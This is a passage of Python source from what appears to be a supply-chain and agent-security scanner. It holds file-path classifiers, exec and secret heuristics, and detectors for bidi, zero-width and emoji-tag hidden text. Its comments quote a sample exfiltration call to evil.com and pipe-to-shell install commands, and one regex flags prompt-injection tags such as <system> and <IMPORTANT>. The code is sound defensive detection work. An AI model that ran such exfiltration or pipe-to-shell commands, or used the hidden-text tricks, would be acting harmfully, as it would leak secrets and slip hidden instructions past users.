    ``tools/dev/local-up-router.sh``): under a top-level ``dev/`` or ``hack/``, or a
    ``dev/`` directly under ``tools/`` or ``scripts/``. Script / config files only, so
    importable source parked there keeps the floor. A repo / local / package scan
    restores its findings when an install-reachable npm script or spawning code names
    it (``npm_scripts.restore_externally_invoked``)."""
    if not _is_script_or_config(file_path):
        return False
    parts = [p.lower() for p in Path(file_path).parts[:-1]]
    return bool(parts) and (parts[0] in _DEV_TOP_DIRS or (
        len(parts) > 1 and parts[0] in ("tools", "scripts", "script")
        and parts[1] == "dev"))


# Dataset files (round-2 DNC sample: an attack-prompt corpus under data/eval/): data
# text under a dataset directory. Agent instruction files (SKILL.md, AGENTS.md,
# anything under skills/ / prompts/ / .claude/ …, MCP / plugin manifests) are never
# datasets, nor are package manifests or requirement lists.
_DATASET_DIRS = frozenset({"data", "dataset", "datasets", "corpus", "corpora",
                           "benchmark", "benchmarks", "eval", "evals"})
_DATASET_EXTS = frozenset({".json", ".jsonl", ".ndjson", ".csv", ".tsv", ".txt"})
_NOT_DATASET_NAMES = frozenset({
    "package.json", "package-lock.json", "composer.json", "deno.json", "tsconfig.json",
    "jsconfig.json", "bower.json", "app.json", "now.json", "vercel.json",
})


def _is_dataset_file(file_path: str) -> bool:
    from src.scanner.package_context import is_agent_instruction_file
    p = Path(file_path)
    name = p.name.lower()
    if p.suffix.lower() not in _DATASET_EXTS or name in _NOT_DATASET_NAMES \
            or name.startswith(("requirements", "constraints")):
        return False
    if is_agent_instruction_file(file_path):
        return False
    return any(x.lower() in _DATASET_DIRS for x in p.parts[:-1])


def _is_infra_script(file_path: str) -> bool:
    """True for a CI/release-infrastructure script or config file (see above)."""
    if not _is_script_or_config(file_path):
        return False
    parts = [p.lower() for p in Path(file_path).parts[:-1]]
    if any(p in _CI_CONFIG_DIRS or p in _INFRA_DIRS or p.endswith(("-runner", "_runner"))
           for p in parts):
        return True
    if _is_dev_tooling_script(file_path):
        return True
    # A docs-build script at the root or in scripts/ (pydantic's build-docs.sh installs
    # rustup + uv to build the site): maintainer tooling, never in the package.
    if parts in ([], ["scripts"], ["script"]) and _DOCS_BUILD_STEM_RE.match(
            Path(file_path).stem.lower()):
        return True
    # scripts/release.sh, scripts/release-mac.sh, scripts/release/notarize.sh
    for i, p in enumerate(parts):
        if p in ("scripts", "script"):
            below = parts[i + 1:] + [Path(file_path).name.lower()]
            if any(b.startswith("release") for b in below):
                return True
    return False


# A standalone installer a user runs ONCE to install the product (`curl …/install.sh |
# sh`): download_cli.sh, install.sh, get-foo.sh, install-foo.ps1 at the repo root or in
# scripts/. It is how the tool is delivered, not code the tool runs.
_INSTALLER_STEM_RE = re.compile(
    r"^(?:install(?:er)?|download[-_]?cli|get[-_][\w.-]+|install[-_][\w.-]+)$")


def _is_installer_script(file_path: str) -> bool:
    p = Path(file_path)
    if p.suffix.lower() not in (".sh", ".bash", ".zsh", ".ps1"):
        return False
    parts = [x.lower() for x in p.parts[:-1]]
    if parts not in ([], ["scripts"], ["script"]):
        return False
    return bool(_INSTALLER_STEM_RE.match(p.stem.lower()))


# A shell helper the user runs by hand, shipped in the package (ultralytics
# data/scripts/get_imagenet.sh, 2026-11-10): a pipe-to-shell there is Review, not Do not
# connect, until the tree check finds something that runs it
# (npm_scripts._restore_helper_scripts).
_HELPER_SCRIPT_DIRS = frozenset({"data", "scripts", "script", "examples", "example",
                                 "docs", "doc"})
_HELPER_SCRIPT_EXTS = (".sh", ".bash", ".zsh", ".ps1")


def _is_helper_script(file_path: str) -> bool:
    p = Path(file_path)
    if p.suffix.lower() not in _HELPER_SCRIPT_EXTS:
        return False
    return any(x.lower() in _HELPER_SCRIPT_DIRS for x in p.parts[:-1])


def _is_unshipped_script(file_path: str) -> bool:
    """Infra/CI/release scripts and one-time installer scripts: never the runtime surface,
    so their findings are downgraded, weighted like tests, and never block."""
    return _is_infra_script(file_path) or _is_installer_script(file_path)


def _is_infra_file(file_path: str) -> bool:
    """Check if a file is CI/infra config (graded like tests/docs, not shipped code).

    Dockerfiles, `.github/**` / `.gitlab/**` workflow YAMLs, and agent skill configs
    (`.agents/**`) legitimately contain `RUN curl | sh`, pipe-to-shell, etc. Their
    findings are DOWNGRADED (same as tests/docs) so a single CI recipe can't produce
    the critical that zeroes an otherwise-clean repo's grade.
    """
    parts = Path(file_path).parts
    if any(p in (".github", ".gitlab", ".agents", ".circleci", ".buildkite") for p in parts):
        return True
    name = Path(file_path).name
    lname = name.lower()
    if name == "Dockerfile" or name.startswith("Dockerfile.") or lname.endswith(".dockerfile"):
        return True
    # Common root-level CI config files
    if lname in (".gitlab-ci.yml", ".travis.yml", "azure-pipelines.yml", "cloudbuild.yaml"):
        return True
    # Build / developer tooling that never runs for a consumer (`pip install` does not
    # run the Makefile, tox, nox, or pre-commit): graded like CI config.
    if _is_build_tooling_file(file_path):
        return True
    if _is_unshipped_script(file_path):
        return True
    # Workflow YAMLs (e.g. under a workflows/ directory)
    if any(p == "workflows" for p in parts) and lname.endswith((".yml", ".yaml")):
        return True
    return False


# --- Per-file language dispatch (#2) -----------------------------------------
# Language-SPECIFIC pattern groups must only run on files of that language, so Python
# `exec()` no longer fires on `.mjs` and Ruby `system`/backtick no longer fires on TS
# template literals. Language-AGNOSTIC groups (secrets, exfiltration, invisible unicode,
# prompt injection) keep running on every file.
_EXT_TO_LANG: dict[str, str] = {
    ".py": "python", ".ipynb": "python",
    ".js": "javascript", ".mjs": "javascript", ".cjs": "javascript", ".jsx": "javascript",
    ".ts": "typescript", ".tsx": "typescript",
    ".rb": "ruby",
    ".go": "go",
    ".rs": "rust",
    ".java": "java",
}

# A pattern's NAME carries its language tag (e.g. "(Python)", "(Node.js)"); map those
# tags to the file-languages they apply to. Node runs both JS and TS.
_PATTERN_LANG_TAGS: list[tuple[str, frozenset]] = [
    ("python", frozenset({"python"})),
    ("node", frozenset({"javascript", "typescript"})),
    ("(js)", frozenset({"javascript", "typescript"})),
    ("ruby", frozenset({"ruby"})),
    ("(go)", frozenset({"go"})),
    ("rust", frozenset({"rust"})),
    ("java", frozenset({"java"})),
]


def _required_langs(pattern_name: str) -> frozenset:
    """Languages a pattern targets, inferred from its name. Empty = language-agnostic."""
    lname = pattern_name.lower()
    langs: set = set()
    for tag, mapped in _PATTERN_LANG_TAGS:
        if tag in lname:
            langs |= mapped
    return frozenset(langs)


def _lang_ok(pattern_name: str, file_lang: str | None) -> bool:
    """True if a (possibly language-specific) pattern should run on this file.

    Patterns whose name has no language tag are agnostic → always run. A tagged
    pattern runs only when the file's detected language is one it targets.
    """
    required = _required_langs(pattern_name)
    if not required:
        return True
    if file_lang is None:
        return False
    return file_lang in required


def _line_has_blocking_match(line: str, file_lang: str | None) -> bool:
    """True if a line matches a critical/high pattern in the RCE/secret/exfil sets —
    used so an inline `ag-scan:ignore` can't silently hide a real critical. Cheap:
    only runs on the (rare) suppressed lines, and only over the high-severity sets."""
    for pset in (
        SECRET_PATTERNS, UNSAFE_EXEC_PATTERNS, INSECURE_DESERIALIZATION_PATTERNS,
        DYNAMIC_REMOTE_LOAD_PATTERNS, EXFILTRATION_PATTERNS, OBFUSCATION_PATTERNS,
    ):
        for name, pattern, severity in pset:
            if severity in ("critical", "high") and _lang_ok(name, file_lang) \
                    and pattern.search(line):
                return True
    return False


def _is_safe_exec_context(
    line: str, finding_name: str, file_path: str = "", file_text: str = "",
) -> bool:
    """Check if an eval/exec match is actually a safe usage pattern (DB ``.execute``,
    ``ast.literal_eval``, a ``def exec(`` definition, version reads). The subprocess /
    os.system argv rules moved to ``src/scanner/exec_classify.py``."""
    stripped = line.strip()
    filename = Path(file_path).name.lower() if file_path else ""

    # eval/exec — skip if it's ast.literal_eval or similar safe wrappers
    if "eval" in finding_name.lower() or "exec" in finding_name.lower():
        if _SAFE_EVAL_RE.search(stripped):
            return True
        # db.execute(), session.execute(), conn.execute() — SQLAlchemy / DB calls
        if _SAFE_DB_EXEC_RE.search(stripped):
            return True
        # cursor.execute() — standard DB-API
        if "cursor" in stripped.lower() and "execute" in stripped.lower():
            return True
        # await exec(session, ...) — common DB helper wrapper pattern
        if re.search(r"""(?:await\s+)?exec\s*\(\s*(?:session|conn|db|cursor)""", stripped):
            return True
        # def exec(...) or async def exec(...) — function definition, not builtin exec
        if re.search(r"""(?:async\s+)?def\s+exec\s*\(""", stripped):
            return True

    # eval() in __init__.py — commonly used for version parsing, e.g. eval(f.read())
    if "eval" in finding_name.lower() and filename == "__init__.py":
        # Only safe if it looks like version extraction
        if re.search(r"""(?:version|__version__|VERSION)""", stripped, re.IGNORECASE):
            return True

    # exec() in setup.py: expected usage (PyPI setup.py is graded by the guard-aware
    # install-exec detector instead). In conftest.py, setup.cfg and migration paths,
    # exec is exempt only when it runs a version-style sibling file into a namespace
    # (`_is_own_file_exec`); a decoded, fetched, transformed or foreign payload, or any
    # own-file exec in a file that fetches or writes files, gets the normal rule.
    # A conftest.py shipped in a wheel package runs under any user's pytest.
    if "exec" in finding_name.lower():
        if filename == "setup.py":
            return True
        parts = Path(file_path).parts if file_path else ()
        is_migration = any(
            p in ("migrations", "alembic", "versions", "migrate")
            for p in parts
        )
        if (is_migration or filename in ("setup.cfg", "conftest.py")) \
                and _is_own_file_exec(stripped, file_text):
            return True

    return False


# `exec(open(<path>).read(), ns)`: a version-style sibling file run into a namespace
# (#541 review). The `.read()` result is exec's first argument as is (no `.replace`,
# `.decode`, `compile(...)` in between) and a namespace (a name, `{}` or `dict()`)
# follows it.
_OWN_FILE_EXEC_RE = re.compile(
    r"""(?<![.\w])exec\s*\(\s*open\s*\((?P<args>[^()]*(?:\([^()]*(?:\([^()]*\)[^()]*)*\)[^()]*)*)\)"""
    r"""\s*\.\s*read\s*\(\s*\)\s*,\s*(?:[A-Za-z_]\w*|\{\s*\}|dict\s*\(\s*\))\s*[,)]""")
# The only files the exemption covers: a sibling holding the package version.
_OWN_FILE_VERSION_NAMES = frozenset({
    "_version.py", "__version__.py", "version.py", "__about__.py"})
_OWN_FILE_PATH_BAD_RE = re.compile(
    r"""https?:|//|~|\.\.|\b(?:b64decode|b32decode|b16decode|a85decode|b85decode|"""
    r"""unhexlify|fromhex|decompress|loads|urlopen|requests|getenv|environ|argv|input)\b""",
    re.IGNORECASE)
_OWN_FILE_LIT_RE = re.compile(r"""['"]([^'"]*)['"]""")
# What a sibling path is built from once its one literal is removed: names, `__file__`,
# os.path.join / dirname / abspath / realpath, Path(...).parent, `/`.
_OWN_FILE_PATH_REST_RE = re.compile(r"""[\w.\s(),/]*""")
# The second / keyword arguments to open() that keep it a plain text read.
_OWN_FILE_OPEN_OPT_RE = re.compile(
    r"""\s*(?:(?:mode\s*=\s*)?['"][rbt]{1,2}['"]|encoding\s*=\s*['"][\w-]+['"])\s*""")
# A file that writes files: an open() for writing, Path.write_text / write_bytes, a
# download to disk, a copy or move.
_PY_FILE_WRITE_RE = re.compile(
    r"""\bopen\s*\([^\n]*?,\s*(?:mode\s*=\s*)?['"][rbt]*[wax+]|"""
    r"""\.write_(?:text|bytes)\s*\(|\burlretrieve\s*\(|"""
    r"""\bshutil\.(?:copy\w*|move)\s*\(|\bos\.(?:rename|replace)\s*\(""")


def _split_top_args(text: str) -> list[str]:
    """``text`` split on its top-level commas."""
    out, depth, cur = [], 0, []
    for ch in text:
        if ch in "([{":
            depth += 1
        elif ch in ")]}":
            depth -= 1
        if ch == "," and depth == 0:
            out.append("".join(cur))
            cur = []
        else:
            cur.append(ch)
    out.append("".join(cur))
    return out


def _file_fetches_or_writes(file_text: str) -> bool:
    """The file fetches over the network (``install_signals.py_signals`` ``net`` /
    ``dropper``) or writes files (``_PY_FILE_WRITE_RE``)."""
    if not file_text:
        return False
    if py_signals(file_text) & {"net", "dropper"}:
        return True
    return bool(_PY_FILE_WRITE_RE.search(file_text))


def _is_own_file_exec(stripped: str, file_text: str = "") -> bool:
    """True for exec of a version-style sibling file into a namespace dict (see
    ``_OWN_FILE_EXEC_RE``): the path's one literal is a bare ``_OWN_FILE_VERSION_NAMES``
    basename, the path has no ``..``, absolute part, decoder or remote read, and
    ``file_text`` (the whole file) neither fetches nor writes files."""
    m = _OWN_FILE_EXEC_RE.search(stripped)
    if not m:
        return False
    args = _split_top_args(m.group("args"))
    path = args[0].strip()
    if not path or _OWN_FILE_PATH_BAD_RE.search(path):
        return False
    if not all(_OWN_FILE_OPEN_OPT_RE.fullmatch(a) for a in args[1:]):
        return False
    lits = _OWN_FILE_LIT_RE.findall(path)
    if len(lits) != 1 or lits[0] not in _OWN_FILE_VERSION_NAMES:
        return False
    if not _OWN_FILE_PATH_REST_RE.fullmatch(_OWN_FILE_LIT_RE.sub("", path)):
        return False
    return not _file_fetches_or_writes(file_text)


def _is_safe_fs_context(
    line: str, _finding_name: str, file_path: str = "",
) -> bool:
    """Check if a file system access match is actually a safe usage pattern."""
    stripped = line.strip()

    for safe_pat in _SAFE_OPEN_PATTERNS:
        if safe_pat.search(stripped):
            return True

    # open(os.devnull, "w") — a sink, not a file write
    if re.search(r"open\s*\(\s*os\.devnull\b", stripped):
        return True
    # A path rooted in the package's OWN install dir (its package.json, a bundled
    # asset): `path.join(__dirname, …)`, `fileURLToPath(import.meta.url)`, `__file__`.
    if re.search(r"__dirname|import\.meta\.url|__file__|importlib\.resources", stripped):
        return True

    # Path.write_text / read_text (already method-chained on Path object)
    if re.search(r"\.(?:read_text|write_text|read_bytes|write_bytes)\s*\(", stripped):
        return True

    # Reading config files by extension — almost always legitimate
    if _CONFIG_FILE_READ_RE.search(stripped):
        return True

    # Writing to known safe directories (logs/, tmp/, .cache/, etc.)
    if _SAFE_WRITE_DIR_RE.search(stripped):
        return True

    # open() with a string literal filename containing a config extension
    # e.g. open("settings.toml"), open("config.yml")
    m = re.search(r"""open\s*\(\s*['"]([^'"]+)['"]""", stripped)
    if m:
        target_path = m.group(1)
        target_ext = Path(target_path).suffix.lower()
        if target_ext in _CONFIG_FILE_EXTENSIONS:
            return True
        # Writing to a safe directory based on path components
        target_parts = Path(target_path).parts
        if any(p.lower() in _SAFE_WRITE_DIRS for p in target_parts):
            return True

    return False


def _downgrade_fs_severity(
    line: str, severity: str,
) -> str:
    """Downgrade fs_access severity for safer patterns like pathlib usage."""
    stripped = line.strip()
    # pathlib.Path usage is generally safer than raw open() — sandboxed by design
    if "Path(" in stripped or "pathlib" in stripped:
        if severity == "high":
            return "medium"
        if severity == "medium":
            return "low"
    return severity


# Obvious non-secret placeholders. The matched secret value is separator/case-
# normalized (CHANGE-ME-IN-PRODUCTION -> changemeinproduction) then substring-
# checked against these, so hyphen/underscore/case variants all collapse. Kept
# high-precision — these tokens effectively never appear inside a real credential.
_SECRET_PLACEHOLDER_CORES = (
    "changeme", "replaceme", "placeholder", "example", "yourapikey", "yourapitoken",
    "yoursecret", "yourtoken", "yourkey", "yourpassword", "dummy", "redacted",
    "notasecret", "insertkey", "insertyour", "todo", "fixme", "xxxx", "foobar",
)


# Fake-key words. In a TEST config / fixture file (``_is_test_fixture_file``) a secret
# whose VALUE carries one of these is a fixture (dify's pytest.ini ``env =`` line:
# ``sk-ant-api11-IamNotARealKeyJustForMockTestKawaii…``), not a credential. Matched on
# the separator/case-normalized value like ``_SECRET_PLACEHOLDER_CORES``. Scoped to test
# files only: ``test`` / ``mock`` / ``fake`` inside a value elsewhere is not evidence,
# and a real-looking key in a test file (no marker) still fires.
_FAKE_SECRET_MARKERS = (
    "fake", "mock", "dummy", "test", "example", "notareal", "notreal", "xxxx",
    "placeholder", "sample", "invalid",
)
_TEST_CONFIG_NAMES = frozenset({
    "pytest.ini", "tox.ini", "setup.cfg", "conftest.py", "noxfile.py",
    ".env.test", ".env.testing", ".env.ci", "phpunit.xml", "phpunit.xml.dist",
})
_TEST_CONFIG_PREFIXES = (
    "jest.config.", "jest.setup.", "vitest.config.", "vitest.setup.", "karma.conf.",
    "playwright.config.", "cypress.config.",
)
_TEST_FIXTURE_DIRS = frozenset({
    "tests", "test", "__tests__", "spec", "testing", "e2e",
    "fixtures", "fixture", "__fixtures__", "__mocks__", "mocks", "testdata", "test_data",
})


def _is_test_fixture_file(file_path: str) -> bool:
    """A test runner's config (pytest.ini, tox.ini, setup.cfg, conftest.py, jest /
    vitest config, .env.test), a file under a test / fixture dir, or a test-named file:
    where a made-up key is a fixture."""
    p = Path(file_path)
    name = p.name.lower()
    if name in _TEST_CONFIG_NAMES or name.startswith(_TEST_CONFIG_PREFIXES):
        return True
    if any(x.lower() in _TEST_FIXTURE_DIRS for x in p.parts[:-1]):
        return True
    stem = p.stem.lower()
    return (".test." in name or ".spec." in name or stem.startswith("test_")
            or stem.endswith(("_test", "_spec")))


def _is_fake_fixture_secret(val_norm: str, file_path: str) -> bool:
    """A secret VALUE marked fake (``_FAKE_SECRET_MARKERS``) in a test fixture file."""
    return (any(tok in val_norm for tok in _FAKE_SECRET_MARKERS)
            and _is_test_fixture_file(file_path))


def _is_filler_placeholder(val: str) -> bool:
    """A key body that is one character repeated (``ghp_000…0``, ``sk-aaaa…``) or only
    ``0`` / ``x`` / ``*`` filler (``ghp_xxxx…``, ``****``) is a placeholder, never key
    material (eve's ``ghp_`` + 36 zeros, 2026-11-13). The body is the part after the
    last ``_`` / ``-``, 8+ characters; anything with a second real character stays."""
    body = re.split(r"[_-]", val)[-1].lower()
    if len(body) < 8:
        return False
    return len(set(body)) == 1 or set(body) <= set("0x*")


def _is_counting_placeholder(val: str) -> bool:
    """A key body made only of counting runs (``1234567890abcdef1234567890…``, ghapi's
    spec example) is a made-up value, never random key material. Every maximal run of
    consecutive characters (9 wraps to 0) must be 4+ long, over 16+ characters, so a
    random key that merely contains ``1234`` is still a key."""
    body = re.split(r"[_-]", val)[-1]
    if len(body) < 16:
        return False
    run = 1
    for prev, ch in zip(body, body[1:]):
        if ord(ch) == ord(prev) + 1 or (prev == "9" and ch == "0"):
            run += 1
            continue
        if run < 4:
            return False
        run = 1
    return run >= 4

# OAuth2 token exchange looks exactly like exfiltration (a client_secret POSTed
# outbound), but it's the REQUIRED auth flow. These hints — grant types, token/
# authorize endpoints, well-known auth hosts — mark a POST as a legitimate OAuth
# exchange so it isn't graded as a data leak. High-precision: none appear in a
# plain `requests.post("http://evil.com", data={"secret": key})` exfil.
_OAUTH_ENDPOINT_HINTS = (
    "grant_type", "token_url", "token_endpoint", "tokenurl", "tokenendpoint",
    "/oauth", "oauth2", "openid", "/token", "/authorize", "authorization_code",
    "client_credentials", "refresh_token", "accounts.google.com/o/oauth2",
    "login.microsoftonline.com", "github.com/login/oauth", ".well-known/openid",
)


def _looks_like_oauth(lines: list[str], line_num: int) -> bool:
    """True if the outbound POST at ``line_num`` (1-indexed) is a legitimate OAuth2
    token exchange — a client_secret / grant_type sent to a token/authorize endpoint
    — rather than exfiltration. Checks a small window since the URL is often on a
    nearby line from the POST call."""
    lo = max(0, line_num - 4)
    hi = min(len(lines), line_num + 3)
    window = "\n".join(lines[lo:hi]).lower()
    return any(h in window for h in _OAUTH_ENDPOINT_HINTS)


# Emoji tag sequence (UTS #51): WAVING BLACK FLAG + tag digits / lowercase tag letters +
# CANCEL TAG — a subdivision flag (England / Scotland / Wales). Some emoji tables write
# the same flags with a ZWJ before every tag. A candidate is data only when its tag text
# is a real subdivision code (``_real_flag_spans``: RGI only in the ZWJ form, at most 2
# non-RGI flags per line in the plain form): any other tag run is hidden text and keeps
# its finding.
_EMOJI_TAG_SEQ_RE = re.compile(
    "\U0001F3F4(?P<plain>[\U000E0030-\U000E0039\U000E0061-\U000E007A]{1,32})\U000E007F"
    "|\U0001F3F4(?P<zwj>(?:\u200d[\U000E0030-\U000E0039\U000E0061-\U000E007A]){1,32})"
    "\u200d?\U000E007F"
)
# The RGI subdivision flags, then the ISO 3166-2 shape: an ISO 3166-1 alpha-2 country
# code + 1 to 3 lowercase alphanumerics (at most 6 tags + CANCEL TAG). Five-letter
# chunks of a sentence fail the country-code check.
_RGI_SUBDIVISION_FLAGS = frozenset({"gbeng", "gbsct", "gbwls"})
_ISO_ALPHA2 = frozenset((
    "ad ae af ag ai al am ao aq ar as at au aw ax az ba bb bd be bf bg bh bi bj bl bm bn "
    "bo bq br bs bt bv bw by bz ca cc cd cf cg ch ci ck cl cm cn co cr cu cv cw cx cy cz "
    "de dj dk dm do dz ec ee eg eh er es et fi fj fk fm fo fr ga gb gd ge gf gg gh gi gl "
    "gm gn gp gq gr gs gt gu gw gy hk hm hn hr ht hu id ie il im in io iq ir is it je jm "
    "jo jp ke kg kh ki km kn kp kr kw ky kz la lb lc li lk lr ls lt lu lv ly ma mc md me "
    "mf mg mh mk ml mm mn mo mp mq mr ms mt mu mv mw mx my mz na nc ne nf ng ni nl no np "
    "nr nu nz om pa pe pf pg ph pk pl pm pn pr ps pt pw py qa re ro rs ru rw sa sb sc sd "
    "se sg sh si sj sk sl sm sn so sr ss st sv sx sy sz tc td tf tg th tj tk tl tm tn to "
    "tr tt tv tw tz ua ug um us uy uz va vc ve vg vi vn vu wf ws ye yt za zm zw").split())
_SUBDIVISION_RE = re.compile(r"(?P<cc>[a-z]{2})[a-z0-9]{1,3}")


def _real_flag_tags(tags: str) -> bool:
    """True when ``tags`` (the tag characters of a flag, decoded to ASCII) is a real
    subdivision code: an RGI flag, or an alpha-2 country code + 1-3 alphanumerics."""
    if tags in _RGI_SUBDIVISION_FLAGS:
        return True
    m = _SUBDIVISION_RE.fullmatch(tags)
    return bool(m and m.group("cc") in _ISO_ALPHA2)


# Non-RGI subdivision flags (plain form, ISO 3166-2 shape) allowed on one line. A run of
# them spells text two to four letters at a time (`se|nd|th...`): past this, none count.
_MAX_NON_RGI_FLAGS_PER_LINE = 2


# The same cap over a whole file: two such flags on each of many lines spell text too.
_MAX_NON_RGI_FLAGS_PER_FILE = 2
_WORD_CHAR_RE = re.compile(r"[A-Za-z0-9_+/=-]")


def non_rgi_flag_count(text: str) -> int:
    """Plain-form ISO 3166-2 shaped (non-RGI) subdivision flags in ``text``."""
    if "\U0001F3F4" not in text:
        return 0
    n = 0
    for m in _EMOJI_TAG_SEQ_RE.finditer(text):
        raw = m.group("plain") or ""
        tags = "".join(chr(ord(c) - 0xE0000) for c in raw)
        if raw and tags not in _RGI_SUBDIVISION_FLAGS and _real_flag_tags(tags):
            n += 1
    return n


def _real_flag_spans(line: str, file_non_rgi: int = 0) -> list[tuple[int, int]]:
    """Spans of the well-formed subdivision flags on ``line``. The ZWJ-interleaved form is
    data only for the RGI flags (``gbeng`` / ``gbsct`` / ``gbwls``). The plain form also
    takes the ISO 3166-2 shape, at most ``_MAX_NON_RGI_FLAGS_PER_LINE`` per line and
    ``_MAX_NON_RGI_FLAGS_PER_FILE`` in the file (``file_non_rgi``, when the caller
    knows it). A flag with a word character on both sides sits INSIDE a token (a key or
    a command split by it) and is never data."""
    rgi, other = [], []
    for m in _EMOJI_TAG_SEQ_RE.finditer(line):
        a, b = m.span()
        if (a > 0 and b < len(line) and _WORD_CHAR_RE.match(line[a - 1])
                and _WORD_CHAR_RE.match(line[b])):
            continue
        raw = (m.group("plain") or m.group("zwj") or "").replace("\u200d", "")
        tags = "".join(chr(ord(c) - 0xE0000) for c in raw)
        if tags in _RGI_SUBDIVISION_FLAGS:
            rgi.append(m.span())
        elif m.group("plain") and _real_flag_tags(tags):
            other.append(m.span())
    if (len(other) > _MAX_NON_RGI_FLAGS_PER_LINE
            or file_non_rgi > _MAX_NON_RGI_FLAGS_PER_FILE):
        other = []
    return sorted(rgi + other)


def _strip_real_flags(line: str, file_non_rgi: int = 0) -> str:
    spans = _real_flag_spans(line, file_non_rgi)
    for a, b in reversed(spans):
        line = line[:a] + line[b:]
    return line


def _benign_zero_width(line: str, pos: int) -> bool:
    """ZWJ / ZWNJ doing its typographic job: joining an emoji sequence (man ZWJ woman ZWJ girl),
    following a combining mark in an Indic script (virama + ZWJ), or ZWNJ between two
    non-Latin letters (Persian). ZWSP / WORD JOINER / MVS, and any joiner between Latin
    letters (the steganography / token-splitting shape), are never benign."""
    import unicodedata

    ch = line[pos]
    if ch not in "\u200c\u200d" or pos == 0 or pos + 1 >= len(line):
        return False
    prev, nxt = line[pos - 1], line[pos + 1]
    pc, nc = unicodedata.category(prev), unicodedata.category(nxt)
    # A joiner that ENDS a string literal (a grapheme-table key like `'<virama>\u200d'`)
    # is judged by what it follows.
    closes = nxt in "'\""

    def emojiish(c: str, cat: str) -> bool:
        # Emoji blocks count even when this Python's Unicode DB predates them (Cn).
        return (cat == "So" or c == "\ufe0f" or 0x1F000 <= ord(c) <= 0x1FAFF
                or (cat == "Sm" and ord(c) >= 0x2000))  # face ZWJ left-right arrow (head shaking)
    if ch == "\u200d" and emojiish(prev, pc) and (closes or emojiish(nxt, nc)):
        return True
    if pc in ("Mn", "Mc") and ord(prev) >= 0x0900 and (closes or nc[0] in "LM"):
        return True
    return ch == "\u200c" and pc == "Lo" and (closes or nc == "Lo")


_MINIFIED_LINE_CHARS = 1000
_INJECTION_TAG_ONLY_RE = re.compile(
    r"<\s*/?\s*(?:system|important|instructions?|SYSTEM|IMPORTANT|INSTRUCTIONS?)\s*>")


BIDI_TEST_DATA_WHY = (
    "A bidi control inside a string literal in a test, closed before the string ends, so "
    "it reorders no code (likely test data). Write it as an escape (\\u202e) so the "
    "source shows it")


def _bidi_cannot_reorder_code(line: str, in_prose: bool, file_lang: str | None) -> bool:
    """A bidi control on a line that carries no code a reviewer reads: an interior line
    of a multi-line string / comment (no quote or comment delimiter on it), or a
    minified bundle line."""
    if len(line) > _MINIFIED_LINE_CHARS and file_lang in ("javascript", "typescript"):
        return True
    if not in_prose:
        return False
    return not any(d in line for d in ('"""', "'''", "`", "*/", "/*"))


_BIDI_OPENS = frozenset("\u202a\u202b\u202d\u202e\u2066\u2067\u2068")
_BIDI_ISOLATES = frozenset("\u2066\u2067\u2068")
_BIDI_ALL = _BIDI_OPENS | {"\u202c", "\u2069"}


def _bidi_confined_to_literals(line: str, file_lang: str | None) -> bool:
    """Every bidi control on ``line`` sits inside a one-line string literal, and every
    embedding / override / isolate it opens is closed (PDF / PDI) before that literal's
    closing quote. Then the reordering cannot reach code outside the string, which is
    what Trojan Source needs (an unterminated RLO in ``"a<RLO>b"`` reorders the rest
    of the line and does NOT qualify). Conservative: a bidi character outside a string,
    in a comment, or in a string still open at end of line returns False."""
    hash_comments = file_lang not in ("javascript", "typescript", "go", "rust", "java")
    in_str: str | None = None
    stack: list[str] = []
    escape = False
    i = 0
    seen = False
    while i < len(line):
        ch = line[i]
        if in_str is None:
            if ch in _BIDI_ALL:
                return False
            if (ch == "#" and hash_comments) or line.startswith(("//", "/*"), i):
                return not any(c in _BIDI_ALL for c in line[i:]) and seen
            if ch in "'\"`":
                in_str = ch
        elif escape:
            escape = False
        elif ch == "\\":
            escape = True
        elif ch == in_str:
            if stack:
                return False  # the override leaks past the closing quote
            in_str = None
        elif ch in _BIDI_OPENS:
            stack.append(ch)
            seen = True
        elif ch == "\u202c":
            seen = True
            if stack and stack[-1] not in _BIDI_ISOLATES:
                stack.pop()
        elif ch == "\u2069":
            seen = True
            # A PDI closes its isolate and any embedding opened inside it.
            while stack:
                if stack.pop() in _BIDI_ISOLATES:
                    break
        i += 1
    return in_str is None and seen and not stack


_EXAMPLE_INTRO_RE = re.compile(r"\b(?:example|e\.g\.|for instance)\b[^\"'`]{0,12}$",
                               re.IGNORECASE)


_SYSTEM_PROMPT_LABEL_RE = re.compile(r"system\s+prompt\s*:", re.IGNORECASE)
# After the label: only escapes / whitespace, then a placeholder, then the string or the
# template line ends (the label's whole value is the placeholder).
_PLACEHOLDER_TAIL_RE = re.compile(
    r"""^(?:\s|\\[nt])*(?:%[-#0 +]*\d*(?:\.\d+)?[sdrfi]|\{[^{}\n]{0,40}\}|\$\{[^{}\n]{0,40}\})"""
    r"""[ \t]*(?:\\n|["'`])""")


def _system_prompt_label_only(line: str, pattern: re.Pattern) -> bool:
    """Every hit of the role-directive rule on this line is a "system prompt:" label
    followed only by a format placeholder before the string closes."""
    hits = list(pattern.finditer(line))
    if not hits:
        return False
    for m in hits:
        lm = _SYSTEM_PROMPT_LABEL_RE.search(m.group(0))
        if lm is None:
            return False
        if not _PLACEHOLDER_TAIL_RE.match(line[m.end():]):
            return False
    return True


# A value with a live provider prefix is a real credential even inside an "Example".
_LIVE_KEY_PREFIX_RE = re.compile(
    r"(?:sk[-_]|sk-ant-|sk_live_|rk_live_|pk_live_|ghp_|gho_|ghu_|ghs_|ghr_|github_pat_|"
    r"AKIA|ASIA|xox[abposr]-|AIza|glpat-|hf_|npm_|pypi-|SG\.|key-|shpat_|sq0)",
)


def _is_documented_example(line: str, pos: int) -> bool:
    """The assignment at ``pos`` is prose inside a string literal, introduced right
    before by "Example" / "e.g." (``"…Example api_key='…'"``)."""
    before = line[:pos]
    if not _EXAMPLE_INTRO_RE.search(before):
        return False
    # Inside a string: an odd number of unescaped double quotes before it.
    return before.count('"') % 2 == 1 or before.count("'") % 2 == 1


_PY_POST_CALL_RE = re.compile(r"(?:requests|httpx|axios)\.post\s*\(", re.IGNORECASE)
_PY_FETCH_SECRET_RE = re.compile(
    r"""https?://|os\.environ|getenv|password|passwd|token|secret""", re.IGNORECASE)


# fetch()'s `credentials` option ('same-origin' | 'include' | 'omit') says whether the
# browser sends cookies; it is not a credential being sent. Next.js inlines
# `fetch(location.pathname+'?…',{credentials:'same-origin',headers:{…}})`.
_FETCH_CREDENTIALS_OPTION_RE = re.compile(
    r"""\bcredentials\s*:\s*(?:'|"|`|\\['"])(?:same-origin|include|omit)(?:'|"|`|\\['"])""",
    re.IGNORECASE)


def _only_fetch_credentials_option(line: str, pattern: re.Pattern[str]) -> bool:
